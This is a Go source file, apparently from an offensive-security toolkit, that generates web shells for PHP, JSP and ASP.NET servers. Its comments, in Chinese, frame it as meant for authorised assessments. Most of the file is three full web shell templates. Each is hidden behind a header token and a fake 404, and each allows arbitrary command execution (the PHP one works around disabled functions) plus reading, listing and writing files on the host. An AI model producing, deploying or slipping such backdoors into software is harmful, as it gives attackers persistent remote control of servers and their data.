package next

import (
	"context"
	"crypto/sha256"
	"encoding/hex"
	"fmt"
	"regexp"
	"strings"
	"time"
	"unicode/utf8"
)

// webShellAccessToken 只接受可直接放入 JSON/HTTP 头的可见 ASCII。
// 不把调用方令牌写入审计参数、日志或生成结果；产物里只有其 SHA-256 摘要。
const webShellAccessTokenPattern = `^[A-Za-z0-9._~-]{16,128}$`

var webShellAccessToken = regexp.MustCompile(webShellAccessTokenPattern)

const webShellMaxTransferBytes = 16 * 1024 * 1024

type webShellTemplate struct {
	Language string
	Filename string
	Source   string
	Runtime  string
	Notes    []string
}

// webshellGenerateReal 生成适配运行时的最小 Web 管理脚本。
// 这是供已授权评估使用的部署产物生成器；不访问目标、不写入远端、不承诺免杀。
func webshellGenerateReal(_ context.Context, args map[string]any) (any, []any, error) {
	requestedLanguage := strings.ToLower(strings.TrimSpace(argString(args, "language")))
	runtimeHints := argString(args, "runtime_hints")
	var selection webShellRuntimeSelection
	switch requestedLanguage {
	case "", "auto":
		selected, err := inferWebShellRuntime(runtimeHints)
		if err != nil {
			return nil, nil, err
		}
		selection = selected
	case "php", "jsp", "aspx":
		selection = webShellRuntimeSelection{Language: requestedLanguage, Source: "explicit", Confidence: "high", Evidence: []string{}}
	default:
		return nil, nil, fmt.Errorf("%w: language 只支持 auto、php、jsp、aspx", ErrParamInvalid)
	}
	if requestedLanguage != "" && requestedLanguage != "auto" && (len(runtimeHints) > webShellRuntimeHintsMaxBytes || !utf8.ValidString(runtimeHints)) {
		return nil, nil, fmt.Errorf("%w: runtime_hints 须为合法 UTF-8 且不超过 %d 字节", ErrParamInvalid, webShellRuntimeHintsMaxBytes)
	}
	language := selection.Language
	token := argString(args, "access_token")
	generatedToken := false
	if token == "" {
		var err error
		token, err = newWebShellAccessToken()
		if err != nil {
			return nil, nil, fmt.Errorf("webshell_generate: 无法生成随机访问令牌")
		}
		generatedToken = true
	} else if !webShellAccessToken.MatchString(token) {
		return nil, nil, fmt.Errorf("%w: access_token 须为 16-128 位且仅含字母、数字、点、下划线、波浪号或连字符", ErrParamInvalid)
	}

	var spec webShellTemplate
	switch language {
	case "php":
		spec = webShellTemplate{
			Language: "php", Filename: "php", Source: phpWebShellTemplate,
			Runtime: "PHP 7.4+；需要启用的 common PHP extensions；命令能力取决于 disable_functions / 进程函数",
		}
	case "jsp":
		spec = webShellTemplate{
			Language: "jsp", Filename: "jsp", Source: jspWebShellTemplate,
			Runtime: "Servlet 容器 JSP 编译器（Java 8+）；需要可写 JSP 部署与容器允许的进程创建能力",
		}
	case "aspx":
		spec = webShellTemplate{
			Language: "aspx", Filename: "aspx", Source: aspxWebShellTemplate,
			Runtime: "ASP.NET Web Forms（.NET Framework 4.x）；命令与文件权限继承应用程序池身份",
		}
	default:
		return nil, nil, fmt.Errorf("%w: language 只支持 auto、php、jsp、aspx", ErrParamInvalid)
	}

	sum := sha256.Sum256([]byte(token))
	digest := hex.EncodeToString(sum[:])
	if !strings.Contains(spec.Source, "{{AUTH_DIGEST}}") {
		return nil, nil, fmt.Errorf("webshell_generate: 模板缺少认证摘要占位符")
	}
	code := strings.ReplaceAll(spec.Source, "{{AUTH_DIGEST}}", digest)
	artifactSum := sha256.Sum256([]byte(code))
	filename := "artex_" + digest[:12] + "." + spec.Filename
	digestHex := hex.EncodeToString(artifactSum[:])
	artifactID, err := webShellArtifactVault.store(language, filename, digestHex, token, []byte(code))
	if err != nil {
		return nil, nil, fmt.Errorf("webshell_generate: 无法创建短期部署凭证")
	}

	notes := []string{
		"将产物部署到已获授权测试的 Web 目录，并在服务端运行时确认脚本处理器已启用。",
		"language=auto 仅按 runtime_hints 中观察到的技术栈线索选择固定模板；查看 language_source、language_confidence、language_evidence 确认适配依据，冲突或未知线索不会冒充高置信适配。",
		"认证失败返回 404；授权通过 HTTP 头 X-Artex-Key 传递原始 access_token，不在查询串、表单或产物正文中保存明文。",
		"所有操作走 URL 编码 POST：action=ping|exec|list|read|write；exec 使用 cmd，list/read/write 使用 path，write 使用 base64 编码的 data。",
		fmt.Sprintf("单次读取或写入上限为 %d 字节；二进制内容以 Base64 传输，命令原始输出按字节 Base64 返回。", webShellMaxTransferBytes),
	}
	switch language {
	case "php":
		notes = append(notes,
			"exec 尝试顺序为 proc_open → shell_exec → exec → system → passthru，跳过 disable_functions 中禁用的函数；全部不可用时返回 no_enabled_command_function，但文件能力仍可能可用。",
			"命令输出在可用时合并标准错误；shell_exec 无法取得退出码时 exit_code 为 null。",
		)
	case "jsp":
		notes = append(notes,
			"exec 在 Windows 使用 cmd.exe /c，在类 Unix 使用 /bin/sh -c，并合并标准错误输出；命令同步等待，不提供独立超时或交互会话。",
			"JSP 依赖容器提供的 java.io / java.nio / javax.servlet 类，本模板不引入第三方依赖。",
		)
	case "aspx":
		notes = append(notes,
			"exec 在 Windows 使用 cmd.exe /d /s /c，在类 Unix 使用 /bin/sh -c；捕获标准输出并返回其 UTF-8 字节。",
			"模板需要 ASP.NET 允许脚本内联执行与进程启动；不通过反射、编码混淆或反调试规避任何防护。",
		)
	}
	notes = append(notes, "产物不包含免杀、AV/EDR/WAF 绕过或提权逻辑；运行时拒绝或缺失依赖时返回真实错误。")

	return map[string]any{
		"artifact_id":            artifactID,
		"artifact_ttl_sec":       int(webShellArtifactTTL / time.Second),
		"access_token_generated": generatedToken,
		"language":               language,
		"language_source":        selection.Source,
		"language_confidence":    selection.Confidence,
		"language_evidence":      selection.Evidence,
		"filename":               filename,
		"artifact_bytes":         len([]byte(code)),
		"artifact_sha256":        digestHex,
		"auth_scheme":            "X-Artex-Key + SHA-256 verifier in artifact; use artifact_id with ARTEX session/deploy tools instead of raw token",
		"auth_header":            "X-Artex-Key",
		"runtime":                spec.Runtime,
		"request_encoding":       "application/x-www-form-urlencoded; charset=UTF-8",
		"actions":                []string{"ping", "exec", "list", "read", "write"},
		"max_transfer_bytes":     webShellMaxTransferBytes,
		"capabilities": map[string]any{
			"exec":  "POST cmd=<command>; returns exit_code and output_base64; availability depends on runtime policy",
			"list":  "POST path=<directory>; returns name, type, size and writable fields",
			"read":  "POST path=<file>; returns data_base64 and bytes",
			"write": "POST path=<file>&data=<base64>; returns bytes_written",
		},
		"tailoring_notes": notes,
		"output":          code,
	}, []any{
		map[string]any{"type": "generated_artifact", "language": language, "sha256": hex.EncodeToString(artifactSum[:])},
	}, nil
}

const phpWebShellTemplate = `<?php
declare(strict_types=1);

const ART_MAX_TRANSFER = 16777216;
$expected = '{{AUTH_DIGEST}}';
$provided = (string)($_SERVER['HTTP_X_ARTEX_KEY'] ?? '');

if (!hash_equals($expected, hash('sha256', $provided))) {
    http_response_code(404);
    header('Content-Type: text/plain; charset=utf-8');
    echo 'Not Found';
    exit;
}

header('Content-Type: application/json; charset=utf-8');
header('Cache-Control: no-store');

function art_respond(array $payload, int $status = 200): void
{
    http_response_code($status);
    echo json_encode($payload, JSON_UNESCAPED_SLASHES | JSON_UNESCAPED_UNICODE);
    exit;
}

function art_fail(string $message, int $status = 400): void
{
    art_respond(['ok' => false, 'error' => $message], $status);
}

function art_run_command(string $command, array $disabled): ?array
{
    foreach (['proc_open', 'shell_exec', 'exec', 'system', 'passthru'] as $fn) {
        if (!function_exists($fn) || in_array($fn, $disabled, true)) {
            continue;
        }
        if ($fn === 'proc_open') {
            $pipes = [];
            $proc = @proc_open($command, [0 => ['pipe', 'r'], 1 => ['pipe', 'w'], 2 => ['redirect', 1]], $pipes);
            if (!is_resource($proc)) {
                continue;
            }
            if (isset($pipes[0]) && is_resource($pipes[0])) {
                fclose($pipes[0]);
            }
            $output = isset($pipes[1]) && is_resource($pipes[1]) ? stream_get_contents($pipes[1]) : '';
            if (isset($pipes[1]) && is_resource($pipes[1])) {
                fclose($pipes[1]);
            }
            $code = proc_close($proc);
            return ['function' => $fn, 'exit_code' => $code, 'output_base64' => base64_encode(is_string($output) ? $output : '')];
        }
        if ($fn === 'shell_exec') {
            $output = @shell_exec($command);
            return ['function' => $fn, 'exit_code' => null, 'output_base64' => base64_encode(is_string($output) ? $output : '')];
        }
        if ($fn === 'exec') {
            $lines = [];
            $code = 0;
            @exec($command, $lines, $code);
            return ['function' => $fn, 'exit_code' => $code, 'output_base64' => base64_encode(implode("\n", $lines))];
        }
        $code = 0;
        ob_start();
        if ($fn === 'system') {
            @system($command, $code);
        } else {
            @passthru($command, $code);
        }
        $output = ob_get_clean();
        return ['function' => $fn, 'exit_code' => $code, 'output_base64' => base64_encode(is_string($output) ? $output : '')];
    }
    return null;
}

$action = (string)($_POST['action'] ?? 'ping');

if ($action === 'ping') {
    $user = getenv('USERNAME');
    if ($user === false || $user === '') {
        $user = getenv('USER');
    }
    $cwd = getcwd();
    $ping = [
        'ok' => true,
        'os' => PHP_OS_FAMILY,
        'runtime' => 'PHP ' . PHP_VERSION,
        'user' => ($user === false || $user === '') ? 'unknown' : $user,
        'cwd' => $cwd === false ? '' : $cwd,
    ];
    $challenge = (string)($_POST['challenge'] ?? '');
    if ($challenge !== '') {
        if (!preg_match('/\A[A-Za-z0-9._~-]{16,128}\z/D', $challenge)) {
            art_fail('invalid_challenge');
        }
        $ping['proof_algorithm'] = 'HMAC-SHA256';
        $ping['proof'] = hash_hmac('sha256', $challenge, $expected);
    }
    art_respond($ping);
}

if ($action === 'exec') {
    $command = (string)($_POST['cmd'] ?? '');
    if (trim($command) === '') {
        art_fail('cmd_required');
    }
    $disabled = array_filter(array_map('trim', explode(',', (string)ini_get('disable_functions'))), static function ($name): bool {
        return $name !== '';
    });
    $result = art_run_command($command, $disabled);
    if ($result === null) {
        art_fail('no_enabled_command_function', 501);
    }
    art_respond(array_merge(['ok' => true], $result));
}

if ($action === 'list') {
    $path = (string)($_POST['path'] ?? '');
    if ($path === '' || !@is_dir($path)) {
        art_fail('not_a_directory');
    }
    $names = @scandir($path);
    if ($names === false) {
        art_fail('list_failed', 500);
    }
    $entries = [];
    foreach ($names as $name) {
        if ($name === '.' || $name === '..') {
            continue;
        }
        $full = rtrim($path, DIRECTORY_SEPARATOR) . DIRECTORY_SEPARATOR . $name;
        $isDir = @is_dir($full);
        $entries[] = [
            'name' => $name,
            'type' => $isDir ? 'dir' : 'file',
            'size' => $isDir ? 0 : (int)@filesize($full),
            'writable' => @is_writable($full),
        ];
    }
    $real = realpath($path);
    art_respond(['ok' => true, 'path' => $real === false ? $path : $real, 'entries' => $entries]);
}

if ($action === 'read') {
    $path = (string)($_POST['path'] ?? '');
    if ($path === '' || !@is_file($path)) {
        art_fail('not_a_file');
    }
    $size = @filesize($path);
    if ($size === false) {
        art_fail('stat_failed', 500);
    }
    if ($size > ART_MAX_TRANSFER) {
        art_fail('file_too_large', 413);
    }
    $data = @file_get_contents($path);
    if ($data === false) {
        art_fail('read_failed', 500);
    }
    art_respond(['ok' => true, 'path' => $path, 'bytes' => strlen($data), 'data_base64' => base64_encode($data)]);
}

if ($action === 'write') {
    $path = (string)($_POST['path'] ?? '');
    if ($path === '') {
        art_fail('path_required');
    }
    $data = base64_decode((string)($_POST['data'] ?? ''), true);
    if ($data === false) {
        art_fail('invalid_base64');
    }
    if (strlen($data) > ART_MAX_TRANSFER) {
        art_fail('payload_too_large', 413);
    }
    $written = @file_put_contents($path, $data);
    if ($written === false) {
        art_fail('write_failed', 500);
    }
    art_respond(['ok' => true, 'path' => $path, 'bytes_written' => $written]);
}

art_fail('unknown_action');
`

const jspWebShellTemplate = `<%@ page contentType="application/json;charset=UTF-8" pageEncoding="UTF-8" import="java.io.*,java.nio.charset.StandardCharsets,java.nio.file.*,java.security.MessageDigest,java.util.*,javax.servlet.http.*,javax.crypto.*,javax.crypto.spec.*" %><%!
private static final String AUTH_DIGEST = "{{AUTH_DIGEST}}";
private static final int MAX_TRANSFER = 16777216;

private static boolean artAuthorize(HttpServletRequest request) throws Exception {
    String provided = request.getHeader("X-Artex-Key");
    if (provided == null) return false;
    byte[] actual = MessageDigest.getInstance("SHA-256").digest(provided.getBytes(StandardCharsets.UTF_8));
    byte[] expected = new byte[32];
    for (int i = 0; i < expected.length; i++) {
        expected[i] = (byte)Integer.parseInt(AUTH_DIGEST.substring(i * 2, i * 2 + 2), 16);
    }
    if (actual.length != expected.length) return false;
    int diff = 0;
    for (int i = 0; i < expected.length; i++) diff |= actual[i] ^ expected[i];
    return diff == 0;
}

private static String artJson(String value) {
    if (value == null) return "";
    StringBuilder out = new StringBuilder();
    for (int i = 0; i < value.length(); i++) {
        char c = value.charAt(i);
        switch (c) {
            case '\\': out.append("\\\\"); break;
            case '"': out.append("\\\""); break;
            case '\n': out.append("\\n"); break;
            case '\r': out.append("\\r"); break;
            case '\t': out.append("\\t"); break;
            case '\b': out.append("\\b"); break;
            case '\f': out.append("\\f"); break;
            default:
                if (c < 0x20) out.append(String.format("\\u%04x", (int)c));
                else out.append(c);
        }
    }
    return out.toString();
}

private static String artProof(String challenge) throws Exception {
    Mac mac = Mac.getInstance("HmacSHA256");
    mac.init(new SecretKeySpec(AUTH_DIGEST.getBytes(StandardCharsets.US_ASCII), "HmacSHA256"));
    byte[] raw = mac.doFinal(challenge.getBytes(StandardCharsets.UTF_8));
    StringBuilder hex = new StringBuilder(raw.length * 2);
    for (byte b : raw) hex.append(String.format("%02x", b & 0xff));
    return hex.toString();
}

private static byte[] artReadAll(InputStream input) throws IOException {
    try (InputStream in = input; ByteArrayOutputStream out = new ByteArrayOutputStream()) {
        byte[] buffer = new byte[8192];
        int n;
        while ((n = in.read(buffer)) != -1) out.write(buffer, 0, n);
        return out.toByteArray();
    }
}

private static void artWrite(HttpServletResponse response, int status, String json) throws IOException {
    response.setStatus(status);
    response.setContentType("application/json;charset=UTF-8");
    response.setHeader("Cache-Control", "no-store");
    response.getWriter().print(json);
    response.getWriter().flush();
}

private static void artFail(HttpServletResponse response, int status, String error) throws IOException {
    artWrite(response, status, "{\"ok\":false,\"error\":\"" + artJson(error) + "\"}");
}
%><%
request.setCharacterEncoding("UTF-8");
if (!artAuthorize(request)) {
    response.setStatus(404);
    response.setContentType("text/plain;charset=UTF-8");
    response.getWriter().print("Not Found");
    return;
}
String action = request.getParameter("action");
if (action == null || action.isEmpty()) action = "ping";
try {
    if ("ping".equals(action)) {
        String os = System.getProperty("os.name", "unknown");
        String runtime = "Java " + System.getProperty("java.version", "unknown");
        String user = System.getProperty("user.name", "unknown");
        String cwd = System.getProperty("user.dir", "");
        String extra = "";
        String challenge = request.getParameter("challenge");
        if (challenge != null && !challenge.isEmpty()) {
            if (!challenge.matches("[A-Za-z0-9._~-]{16,128}")) {
                artFail(response, 400, "invalid_challenge");
                return;
            }
            extra = ",\"proof_algorithm\":\"HMAC-SHA256\",\"proof\":\"" + artProof(challenge) + "\"";
        }
        artWrite(response, 200, "{\"ok\":true,\"os\":\"" + artJson(os) + "\",\"runtime\":\"" + artJson(runtime)
            + "\",\"user\":\"" + artJson(user) + "\",\"cwd\":\"" + artJson(cwd) + "\"" + extra + "}");
        return;
    }
    if ("exec".equals(action)) {
        String command = request.getParameter("cmd");
        if (command == null || command.trim().isEmpty()) {
            artFail(response, 400, "cmd_required");
            return;
        }
        String os = System.getProperty("os.name", "").toLowerCase(Locale.ROOT);
        ProcessBuilder builder = os.contains("win")
            ? new ProcessBuilder("cmd.exe", "/d", "/s", "/c", command)
            : new ProcessBuilder("/bin/sh", "-c", command);
        builder.redirectErrorStream(true);
        Process process = builder.start();
        byte[] output = artReadAll(process.getInputStream());
        int exitCode = process.waitFor();
        String encoded = Base64.getEncoder().encodeToString(output);
        artWrite(response, 200, "{\"ok\":true,\"function\":\"ProcessBuilder\",\"exit_code\":" + exitCode
            + ",\"output_base64\":\"" + encoded + "\"}");
        return;
    }
    if ("list".equals(action)) {
        String path = request.getParameter("path");
        if (path == null || path.isEmpty()) {
            artFail(response, 400, "path_required");
            return;
        }
        File dir = new File(path);
        if (!dir.isDirectory()) {
            artFail(response, 400, "not_a_directory");
            return;
        }
        File[] children = dir.listFiles();
        StringBuilder entries = new StringBuilder();
        if (children != null) {
            for (int i = 0; i < children.length; i++) {
                if (i > 0) entries.append(',');
                File child = children[i];
                boolean isDir = child.isDirectory();
                entries.append("{\"name\":\"").append(artJson(child.getName()))
                    .append("\",\"type\":\"").append(isDir ? "dir" : "file")
                    .append("\",\"size\":").append(isDir ? 0 : child.length())
                    .append(",\"writable\":").append(child.canWrite()).append('}');
            }
        }
        artWrite(response, 200, "{\"ok\":true,\"path\":\"" + artJson(dir.getAbsolutePath())
            + "\",\"entries\":[" + entries.toString() + "]}");
        return;
    }
    if ("read".equals(action)) {
        String path = request.getParameter("path");
        if (path == null || path.isEmpty()) {
            artFail(response, 400, "path_required");
            return;
        }
        Path file = Paths.get(path);
        if (!Files.isRegularFile(file)) {
            artFail(response, 400, "not_a_file");
            return;
        }
        long size = Files.size(file);
        if (size > MAX_TRANSFER) {
            artFail(response, 413, "file_too_large");
            return;
        }
        byte[] data = Files.readAllBytes(file);
        artWrite(response, 200, "{\"ok\":true,\"path\":\"" + artJson(path) + "\",\"bytes\":" + data.length
            + ",\"data_base64\":\"" + Base64.getEncoder().encodeToString(data) + "\"}");
        return;
    }
    if ("write".equals(action)) {
        String path = request.getParameter("path");
        if (path == null || path.isEmpty()) {
            artFail(response, 400, "path_required");
            return;
        }
        byte[] data;
        try {
            data = Base64.getDecoder().decode(request.getParameter("data"));
        } catch (IllegalArgumentException | NullPointerException e) {
            artFail(response, 400, "invalid_base64");
            return;
        }
        if (data.length > MAX_TRANSFER) {
            artFail(response, 413, "payload_too_large");
            return;
        }
        Path file = Paths.get(path);
        Files.write(file, data);
        artWrite(response, 200, "{\"ok\":true,\"path\":\"" + artJson(path) + "\",\"bytes_written\":" + data.length + "}");
        return;
    }
    artFail(response, 400, "unknown_action");
} catch (Exception e) {
    artFail(response, 500, e.getClass().getSimpleName() + ": " + e.getMessage());
}
%>`

const aspxWebShellTemplate = `<%@ Page Language="C#" ResponseEncoding="utf-8" %>
<%@ Import Namespace="System" %>
<%@ Import Namespace="System.IO" %>
<%@ Import Namespace="System.Text" %>
<%@ Import Namespace="System.Web" %>
<%@ Import Namespace="System.Security.Cryptography" %>
<%@ Import Namespace="System.Diagnostics" %>
<script runat="server">
static readonly string AuthDigest = "{{AUTH_DIGEST}}";
const int MaxTransfer = 16777216;

static bool ArtAuthorize(HttpRequest request) {
    string provided = request.Headers["X-Artex-Key"];
    if (string.IsNullOrEmpty(provided)) return false;
    using (SHA256 sha = SHA256.Create()) {
        byte[] actual = sha.ComputeHash(Encoding.UTF8.GetBytes(provided));
        byte[] expected = new byte[32];
        for (int i = 0; i < expected.Length; i++) {
            expected[i] = Convert.ToByte(AuthDigest.Substring(i * 2, 2), 16);
        }
        if (actual.Length != expected.Length) return false;
        int diff = 0;
        for (int i = 0; i < expected.Length; i++) diff |= actual[i] ^ expected[i];
        return diff == 0;
    }
}

static bool ArtValidChallenge(string value) {
    if (string.IsNullOrEmpty(value) || value.Length < 16 || value.Length > 128) return false;
    foreach (char c in value) {
        bool ok = (c >= 'A' && c <= 'Z') || (c >= 'a' && c <= 'z') || (c >= '0' && c <= '9')
            || c == '.' || c == '_' || c == '~' || c == '-';
        if (!ok) return false;
    }
    return true;
}

static string ArtProof(string challenge) {
    using (HMACSHA256 hmac = new HMACSHA256(Encoding.ASCII.GetBytes(AuthDigest))) {
        byte[] raw = hmac.ComputeHash(Encoding.UTF8.GetBytes(challenge));
        StringBuilder hex = new StringBuilder(raw.Length * 2);
        foreach (byte b in raw) hex.Append(b.ToString("x2"));
        return hex.ToString();
    }
}

static string ArtJson(string value) {
    if (value == null) return "";
    StringBuilder output = new StringBuilder();
    foreach (char c in value) {
        switch (c) {
            case '\\': output.Append("\\\\"); break;
            case '"': output.Append("\\\""); break;
            case '\n': output.Append("\\n"); break;
            case '\r': output.Append("\\r"); break;
            case '\t': output.Append("\\t"); break;
            case '\b': output.Append("\\b"); break;
            case '\f': output.Append("\\f"); break;
            default:
                if (c < ' ') output.Append("\\u").Append(((int)c).ToString("x4"));
                else output.Append(c);
                break;
        }
    }
    return output.ToString();
}

static void ArtWrite(HttpResponse response, int status, string body, string contentType) {
    response.StatusCode = status;
    response.ContentType = contentType;
    response.AppendHeader("Cache-Control", "no-store");
    response.Write(body);
    response.Flush();
}

static void ArtWrite(HttpResponse response, int status, string body) {
    ArtWrite(response, status, body, "application/json; charset=utf-8");
}

static void ArtFail(HttpResponse response, int status, string error) {
    ArtWrite(response, status, "{\"ok\":false,\"error\":\"" + ArtJson(error) + "\"}");
}

protected void Page_Load(object sender, EventArgs e) {
    if (!ArtAuthorize(Request)) {
        ArtWrite(Response, 404, "Not Found", "text/plain; charset=utf-8");
        return;
    }
    string action = Request.Form["action"] ?? "ping";
    try {
        if (action == "ping") {
            string os = Environment.OSVersion.VersionString ?? "";
            string runtime = "ASP.NET " + Environment.Version.ToString();
            string user = Environment.UserName ?? "";
            string cwd = Environment.CurrentDirectory ?? "";
            string extra = "";
            string challenge = Request.Form["challenge"] ?? "";
            if (challenge.Length > 0) {
                if (!ArtValidChallenge(challenge)) {
                    ArtFail(Response, 400, "invalid_challenge");
                    return;
                }
                extra = ",\"proof_algorithm\":\"HMAC-SHA256\",\"proof\":\"" + ArtProof(challenge) + "\"";
            }
            ArtWrite(Response, 200, "{\"ok\":true,\"os\":\"" + ArtJson(os) + "\",\"runtime\":\"" + ArtJson(runtime)
                + "\",\"user\":\"" + ArtJson(user) + "\",\"cwd\":\"" + ArtJson(cwd) + "\"" + extra + "}");
            return;
        }
        if (action == "exec") {
            string command = Request.Form["cmd"] ?? "";
            if (command.Trim().Length == 0) {
                ArtFail(Response, 400, "cmd_required");
                return;
            }
            ProcessStartInfo start = new ProcessStartInfo();
            if (Path.DirectorySeparatorChar == '\\') {
                start.FileName = "cmd.exe";
                start.Arguments = "/d /s /c \"" + command + "\"";
            } else {
                start.FileName = "/bin/sh";
                start.Arguments = "-c \"" + command.Replace("\\", "\\\\").Replace("\"", "\\\"") + "\"";
            }
            start.UseShellExecute = false;
            start.CreateNoWindow = true;
            start.RedirectStandardOutput = true;
            using (Process process = Process.Start(start)) {
                if (process == null) {
                    ArtFail(Response, 500, "process_start_failed");
                    return;
                }
                string output = process.StandardOutput.ReadToEnd();
                process.WaitForExit();
                byte[] bytes = Encoding.UTF8.GetBytes(output);
                ArtWrite(Response, 200, "{\"ok\":true,\"function\":\"Process.Start\",\"exit_code\":" + process.ExitCode
                    + ",\"output_base64\":\"" + Convert.ToBase64String(bytes) + "\"}");
                return;
            }
        }
        if (action == "list") {
            string path = Request.Form["path"] ?? "";
            if (path.Trim().Length == 0) {
                ArtFail(Response, 400, "path_required");
                return;
            }
            DirectoryInfo dir = new DirectoryInfo(path);
            if (!dir.Exists) {
                ArtFail(Response, 400, "not_a_directory");
                return;
            }
            StringBuilder entries = new StringBuilder();
            int count = 0;
            foreach (FileSystemInfo item in dir.EnumerateFileSystemInfos()) {
                if (count++ > 0) entries.Append(',');
                bool isDir = item is DirectoryInfo;
                long size = 0;
                if (!isDir) {
                    try { size = ((FileInfo)item).Length; } catch { size = 0; }
                }
                entries.Append("{\"name\":\"").Append(ArtJson(item.Name))
                    .Append("\",\"type\":\"").Append(isDir ? "dir" : "file")
                    .Append("\",\"size\":").Append(size)
                    .Append(",\"writable\":").Append((item.Attributes & FileAttributes.ReadOnly) == 0).Append('}');
            }
            ArtWrite(Response, 200, "{\"ok\":true,\"path\":\"" + ArtJson(dir.FullName)
                + "\",\"entries\":[" + entries.ToString() + "]}");
            return;
        }
        if (action == "read") {
            string path = Request.Form["path"] ?? "";
            if (path.Trim().Length == 0) {
                ArtFail(Response, 400, "path_required");
                return;
            }
            FileInfo info = new FileInfo(path);
            if (!info.Exists) {
                ArtFail(Response, 400, "not_a_file");
                return;
            }
            if (info.Length > MaxTransfer) {
                ArtFail(Response, 413, "file_too_large");
                return;
            }
            byte[] data = File.ReadAllBytes(info.FullName);
            ArtWrite(Response, 200, "{\"ok\":true,\"path\":\"" + ArtJson(path) + "\",\"bytes\":" + data.Length
                + ",\"data_base64\":\"" + Convert.ToBase64String(data) + "\"}");
            return;
        }
        if (action == "write") {
            string path = Request.Form["path"] ?? "";
            if (path.Trim().Length == 0) {
                ArtFail(Response, 400, "path_required");
                return;
            }
            byte[] data;
            try {
                data = Convert.FromBase64String(Request.Form["data"] ?? "");
            } catch (FormatException) {
                ArtFail(Response, 400, "invalid_base64");
                return;
            }
            if (data.Length > MaxTransfer) {
                ArtFail(Response, 413, "payload_too_large");
                return;
            }
            File.WriteAllBytes(path, data);
            ArtWrite(Response, 200, "{\"ok\":true,\"path\":\"" + ArtJson(path)
                + "\",\"bytes_written\":" + data.Length + "}");
            return;
        }
        ArtFail(Response, 400, "unknown_action");
    } catch (Exception ex) {
        ArtFail(Response, 500, ex.GetType().Name + ": " + ex.Message);
    }
}
</script>`
